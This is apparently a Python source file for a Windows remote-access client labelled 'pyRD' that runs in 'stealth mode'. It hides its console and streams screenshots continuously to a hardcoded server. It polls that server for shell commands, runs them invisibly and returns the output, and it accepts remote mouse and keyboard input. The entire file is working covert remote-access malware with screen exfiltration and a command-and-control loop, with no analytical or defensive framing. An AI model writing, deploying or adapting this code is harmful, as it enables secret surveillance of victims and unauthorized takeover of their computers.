import requests, time, threading, subprocess, os, io, sys
import ctypes
from ctypes import wintypes
from PIL import Image, ImageGrab

SERVER = "http://192.168.8.100:5000"

CWD = os.getcwd()
cwd_lock = threading.Lock()

# hide console window
def hide_console():
    if sys.platform == "win32":
        try:
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass

# run commands completely hidden (no window flash)
def run_hidden(cmd, cwd=None):
    startupinfo = subprocess.STARTUPINFO()
    startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    startupinfo.wShowWindow = 0
    
    try:
        proc = subprocess.run(
            cmd,
            shell=True,
            capture_output=True,
            text=True,
            timeout=30,
            cwd=cwd,
            startupinfo=startupinfo,
            creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS
        )
        return proc.stdout + proc.stderr
    except subprocess.TimeoutExpired:
        return "[timed out after 30s]"
    except Exception as e:
        return str(e)

# check for cd command
def is_cd(cmd):
    parts = cmd.strip().lower().split()
    if len(parts) >= 2 and parts[0] in ("cd", "chdir"):
        return " ".join(parts[1:]).strip('"\'')
    return None

# screen capture loop
def capture_loop():
    print("[capture] starting screen capture thread...")
    while True:
        try:
            img = ImageGrab.grab()
            buf = io.BytesIO()
            img.save(buf, format="JPEG", quality=65)
            data = buf.getvalue()
            requests.post(f"{SERVER}/api/frame", data=data, headers={"Content-Type": "image/jpeg"}, timeout=5)
        except:
            pass
        time.sleep(0.18)

# command polling + hidden execution
def command_loop():
    global CWD
    print("[cmd] starting command polling thread...")
    poll_count = 0

    while True:
        try:
            r = requests.get(f"{SERVER}/api/command", timeout=10)
            data = r.json()
            cmd = data.get("command", "").strip()

            if not cmd:
                poll_count += 1
                if poll_count % 20 == 1:
                    print(f"[cmd] polling... (#{poll_count})")
                time.sleep(1)
                continue

            print(f"[cmd] received: {cmd!r}")
            target = is_cd(cmd)

            if target is not None:
                with cwd_lock:
                    try:
                        new = os.path.normpath(os.path.join(CWD, target))
                        if os.path.isdir(new):
                            CWD = new
                            result = {"cmd": cmd, "output": "", "cwd": CWD}
                        else:
                            result = {"cmd": cmd, "error": f"Directory not found: {new}", "cwd": CWD}
                    except Exception as e:
                        result = {"cmd": cmd, "error": str(e), "cwd": CWD}
            else:
                with cwd_lock:
                    run_in = CWD
                out = run_hidden(cmd, run_in)
                
                with cwd_lock:
                    result = {"cmd": cmd, "output": out.strip(), "cwd": CWD}

                preview = out.strip()[:100]
                print(f"[cmd] result: {preview}")

            requests.post(f"{SERVER}/api/result", json=result, timeout=5)

        except requests.exceptions.ConnectionError:
            time.sleep(3)
        except Exception as e:
            print(f"[cmd] error: {e}")
            time.sleep(2)

# remote mouse + keyboard control
def control_loop():
    print("[control] starting remote control thread...")
    while True:
        try:
            r = requests.get(f"{SERVER}/api/control", timeout=8)
            data = r.json()
            
            if data.get("action") == "mouse":
                x = data.get("x", 0)
                y = data.get("y", 0)
                action = data.get("type", "move")
                
                if action == "move":
                    ctypes.windll.user32.SetCursorPos(x, y)
                elif action == "click":
                    ctypes.windll.user32.mouse_event(0x2, 0, 0, 0, 0)
                    ctypes.windll.user32.mouse_event(0x4, 0, 0, 0, 0)
                elif action == "rightclick":
                    ctypes.windll.user32.mouse_event(0x8, 0, 0, 0, 0)
                    ctypes.windll.user32.mouse_event(0x10, 0, 0, 0, 0)
                    
            elif data.get("action") == "keyboard":
                keys = data.get("keys", "")
                if keys:
                    escaped = keys.replace("'", "''")
                    os.system(f"powershell -c \"Add-Type -AssemblyName System.Windows.Forms; [System.Windows.Forms.SendKeys]::SendWait('{escaped}')\"")
                    
            time.sleep(0.05)
        except:
            time.sleep(1)

if __name__ == "__main__":
    hide_console()
    print(f"[main] pyRD client starting - stealth mode")
    print(f"[main] server: {SERVER}")

    t1 = threading.Thread(target=capture_loop, daemon=True)
    t2 = threading.Thread(target=command_loop, daemon=True)
    t3 = threading.Thread(target=control_loop, daemon=True)
    
    t1.start()
    t2.start()
    t3.start()

    try:
        while True:
            time.sleep(60)
    except KeyboardInterrupt:
        print("\n[main] shutting down")
